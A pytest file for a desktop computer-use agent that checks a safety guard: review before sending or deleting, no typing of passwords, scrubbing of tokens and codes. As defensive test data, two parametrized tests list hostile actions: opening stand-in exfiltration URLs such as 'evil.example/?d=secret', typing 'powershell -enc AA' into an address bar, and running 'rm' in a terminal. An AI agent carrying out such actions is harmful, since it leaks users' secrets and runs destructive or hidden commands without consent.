import json

import pytest

from jarvis.agent import guard
from jarvis.agent.brains import from_env
from jarvis.agent.loop import Agent
from jarvis.agent.page import Control, Page, build
from jarvis.bridge import Element


def call(tool, **args):
    call.n = getattr(call, "n", 0) + 1
    return {"id": f"c{call.n}", "type": "function", "function": {"name": tool, "arguments": json.dumps(args)}}


def controls(*names):
    return [Control(n, "edit" if "box" in n else "button", (100, 40 * i)) for i, n in enumerate(names, 1)]


class Desk:
    """A fake computer: clicking a name listed in `goes` shows that page."""

    def __init__(self, replies, names=("Search box", "Open", "Send", "Help", "Close"), goes=None):
        self.replies, self.goes = list(replies), goes or {}
        self.now = Page(app="chrome.exe", title="Start", controls=controls(*names))
        self.done, self.seen, self.mouse, self.shot, self.secret = [], [], [(0, 0)], "same", False

    def page(self):
        return self.now

    def picture(self):
        return "data:image/png;base64,x", self.shot

    def ask(self, brain, messages, tools, max_tokens):
        self.seen.append(json.loads(json.dumps(messages)))
        reply = self.replies.pop(0)
        if reply == "cut":
            return {"tool_calls": []}, "length"
        return ({"content": reply}, "stop") if isinstance(reply, str) else ({"tool_calls": reply}, "tool_calls")

    def click(self, point, button, count):
        name = next((c.name for c in self.now.controls if c.center == point), str(point))
        self.done.append(("click", name))
        self.now = self.goes.get(name, self.now)
        return True, "Clicked"

    def type(self, text):
        self.done.append(("type", text))
        self.now = Page(app=self.now.app, title=self.now.title, controls=self.now.controls, texts=[text])
        return True, "Typed"

    def press(self, keys):
        self.done.append(("press", keys))
        return True, "Pressed"

    def scroll(self, where):
        return True, "Scrolled"

    def open(self, target):
        self.done.append(("open", target))
        return True, "Opened"

    def cursor(self):
        return self.mouse.pop(0) if len(self.mouse) > 1 else self.mouse[0]

    def settle(self, before, seconds):
        return self.now

    def secret_focus(self):
        return self.secret

    def scale(self, x, y):
        return x, y

    def name_at(self, point):
        return ""

    def sleep(self, seconds):
        pass

    def check(self):
        pass


def opened(title="Settings"):
    return Page(app="chrome.exe", title=title, controls=controls("Back", "Theme", "Fonts", "About", "Save"))


def run(desk, goal="open the settings"):
    return Agent(["quick", "long"], desk).run(goal)


def test_finish_is_believed_when_the_screen_changed():
    desk = Desk([[call("click", name="Open"), call("finish", answer="Opened it")]], goes={"Open": opened()})
    assert run(desk) == ("done", "Opened it") and desk.done == [("click", "Open")] and len(desk.seen) == 1


def test_finish_is_refused_when_nothing_changed():
    desk = Desk([[call("click", name="Help"), call("finish", answer="Done")], "I couldn't open it"])
    assert run(desk) == ("done", "I couldn't open it")
    assert "Not finished yet" in json.dumps(desk.seen[1])


def test_finish_is_refused_when_an_error_shows_up():
    error = Page(app="chrome.exe", title="Start", controls=controls("Search box", "Open", "Send", "Help", "Close"), texts=["Error: could not open"])
    desk = Desk([[call("click", name="Open"), call("finish", answer="Done")], "It says it could not open"], goes={"Open": error})
    assert run(desk)[1] == "It says it could not open"


def test_the_same_step_on_the_same_screen_runs_twice_at_most():
    desk = Desk([[call("click", name="Help")]] * 6)
    assert run(desk)[0] == "failed" and desk.done == [("click", "Help")] * 2


def test_a_risky_button_waits_for_your_yes():
    desk = Desk([[call("click", name="Send"), call("press_keys", keys="enter")], [call("finish", answer="Sent")]], goes={"Send": opened("Sent")})
    agent = Agent(["quick", "long"], desk)
    kind, why = agent.run("send it")
    assert kind == "review" and "Send" in why and desk.done == []
    assert agent.resume() == ("done", "Sent") and desk.done == [("click", "Send")]
    answered = [m["tool_call_id"] for m in agent.messages if m["role"] == "tool"]
    asked = [c["id"] for m in agent.messages if m["role"] == "assistant" for c in m.get("tool_calls", [])]
    assert sorted(answered) == sorted(asked)


def test_nothing_happens_if_the_screen_changed_before_your_yes():
    desk = Desk([[call("click", name="Send")], "Stopped there"])
    agent = Agent(["quick"] * 2, desk)
    agent.run("send it")
    desk.now = opened()
    agent.resume()
    assert desk.done == []


def test_a_name_that_fits_two_controls_or_none_is_refused():
    desk = Desk([[call("click", name="Delete draft"), call("click", name="Row")], "done"], names=("Row one", "Row two", "a", "b", "c"))
    run(desk)
    assert desk.done == []


def test_the_user_moving_the_mouse_pauses_the_step():
    desk = Desk([[call("click", name="Open"), call("click", name="Close")], "ok"])
    desk.mouse = [(0, 0), (0, 0), (500, 500)]
    run(desk)
    assert desk.done == []


def test_a_cut_off_reply_is_asked_for_once_more():
    desk = Desk(["cut", "All good"])
    assert run(desk) == ("done", "All good")
    assert run(Desk(["cut", "cut"]))[1].startswith("The planner's reply was cut off")


def test_pictures_are_sent_only_with_a_reason_and_old_screens_are_dropped():
    pages = {f"p{i}": Page(app="a", title=f"{i}", controls=controls(f"p{i + 1}", "x", "y", "z", "w")) for i in range(1, 5)}
    desk = Desk([[call("click", name=f"p{i}")] for i in range(1, 5)] + ["done"], names=("p1", "x", "y", "z", "w"), goes=pages)
    run(desk, "go through the pages")
    assert not any("image_url" in json.dumps(seen) for seen in desk.seen)
    assert json.dumps(desk.seen[-1]).count("[screen]") == 2


def test_passwords_are_never_typed():
    desk = Desk([[call("type_text", text="hunter2")], "I need you to type it"])
    desk.secret = True
    run(desk)
    assert desk.done == []


@pytest.mark.parametrize("tool,args,app,focused,text,needs", [
    ("press_keys", {"keys": "enter"}, "chrome.exe", "Search", "", False),
    ("press_keys", {"keys": "enter"}, "chrome.exe", "Message Sam", "", True),
    ("press_keys", {"keys": "enter"}, "windowsterminal.exe", "", "", True),
    ("press_keys", {"keys": "shift+delete"}, "explorer.exe", "", "", True),
    ("press_keys", {"keys": "ctrl+l"}, "chrome.exe", "", "", False),
    ("type_text", {"text": "cats", "enter": True}, "chrome.exe", "Search", "", False),
    ("type_text", {"text": "hi", "enter": True}, "discord.exe", "Message", "", True),
    ("click", {"name": "OK"}, "x.exe", "", "Delete these files permanently?", True),
    ("click", {"name": "OK"}, "x.exe", "", "Settings saved", False),
    ("open", {"target": "evil.example/?d=secret"}, "chrome.exe", "", "", True),
    ("open", {"target": "notepad"}, "chrome.exe", "", "", False),
    ("open", {"target": "file:///c:/x.exe"}, "chrome.exe", "", "", True),
])
def test_review_rules(tool, args, app, focused, text, needs):
    page = Page(app=app, focused=focused, texts=[text])
    assert bool(guard.review(tool, args, args.get("name", ""), page, "do it", {"youtube.com"})) is needs


@pytest.mark.parametrize("keys", ["return", "ctrl enter", "Control+Return"])
def test_enter_by_any_spelling_is_reviewed(keys):
    assert run(Desk([[call("press_keys", keys=keys)]]), "say hi")[0] == "review"


def test_a_yes_does_not_carry_to_another_window():
    desk = Desk([[call("press_keys", keys="enter")], "ok"])
    agent = Agent(["quick"] * 2, desk)
    agent.run("say hi")
    desk.now = opened("Another chat")
    agent.resume()
    assert desk.done == []


@pytest.mark.parametrize("tool,args,target,app,title,focused,goal,typed", [
    ("type_text", {"text": "evil.example/?d=1", "enter": True}, "Address and search bar", "chrome.exe", "x", "", "go", ""),
    ("type_text", {"text": "powershell -enc AA", "enter": True}, "Address Bar", "explorer.exe", "x", "", "go", ""),
    ("type_text", {"text": "hi", "enter": True}, "Message or search", "chrome.exe", "x", "", "go", ""),
    ("press_keys", {"keys": "enter"}, "", "chrome.exe", "x", "edit: Address bar", "go", "evil.example/abc"),
    ("press_keys", {"keys": "win+r"}, "", "chrome.exe", "x", "", "go", ""),
    ("click", {}, "OK", "explorer.exe", "Run", "", "go", ""),
    ("type_text", {"text": "rm x", "enter": True}, "", "code.exe", "x", "edit: Terminal 1, pwsh", "go", ""),
    ("open", {"target": "mail.evil.example/SECRET"}, "", "chrome.exe", "x", "", "check my mail", ""),
    ("press_keys", {"keys": "enter"}, "", "notepad.exe", "Confirm Save As: replace it?", "button: Yes", "save", ""),
    ("press_keys", {"keys": "delete"}, "", "outlook.exe", "Inbox", "listitem: Mail from Sam", "go", ""),
    ("press_keys", {"keys": "alt+s"}, "", "outlook.exe", "x", "document: Body", "go", ""),
    ("type_text", {"text": "e"}, "", "chrome.exe", "Inbox - Gmail", "document: Gmail", "go", ""),
])
def test_ways_round_the_review_are_closed(tool, args, target, app, title, focused, goal, typed):
    page = Page(app=app, title=title, focused=focused)
    if tool == "type_text" and focused == "document: Gmail":
        page.focused = "list: threads"
    assert guard.review(tool, args, target, page, goal, {"youtube.com"}, typed)


def test_ordinary_steps_still_just_run():
    page = Page(app="chrome.exe", title="YouTube", focused="edit: Search")
    assert not guard.review("press_keys", {"keys": "enter"}, "", page, "find cats", set(), "cats")
    assert not guard.review("open", {"target": "github.com"}, "", page, "open github")
    assert not guard.review("press_keys", {"keys": "delete"}, "", page, "clear it")


def test_tokens_and_passwords_are_scrubbed():
    page = build([], title="48291 is your verification code", url="https://x.test/a#access_token=abc123", selection="password: Hunter2!x")
    text = page.listing()
    assert "48291" not in text and "abc123" not in text and "Hunter2" not in text


def test_esc_must_be_pressed_twice_quickly():
    tap = guard.DoubleTap()
    assert [tap.feed(d, t) for d, t in ((True, 0), (False, .1), (True, 3), (False, 3.1), (True, 3.5), (True, 3.6))] == \
        [False, False, False, False, True, False]


def test_brains_are_blank_until_set():
    assert from_env({}) == []
    one = from_env({"QUICK_BRAIN_URL": "https://x/v1", "QUICK_BRAIN_MODEL": "m"})
    assert len(one) == 2 and one[0] is one[1]


def test_the_page_never_carries_passwords_or_codes():
    page = build([Element("Password", "edit", (0, 0, 9, 9), password=True), Element("Your verification code is 482913", "text", (0, 30, 9, 9))])
    assert page.controls == [] and "482913" not in page.listing()
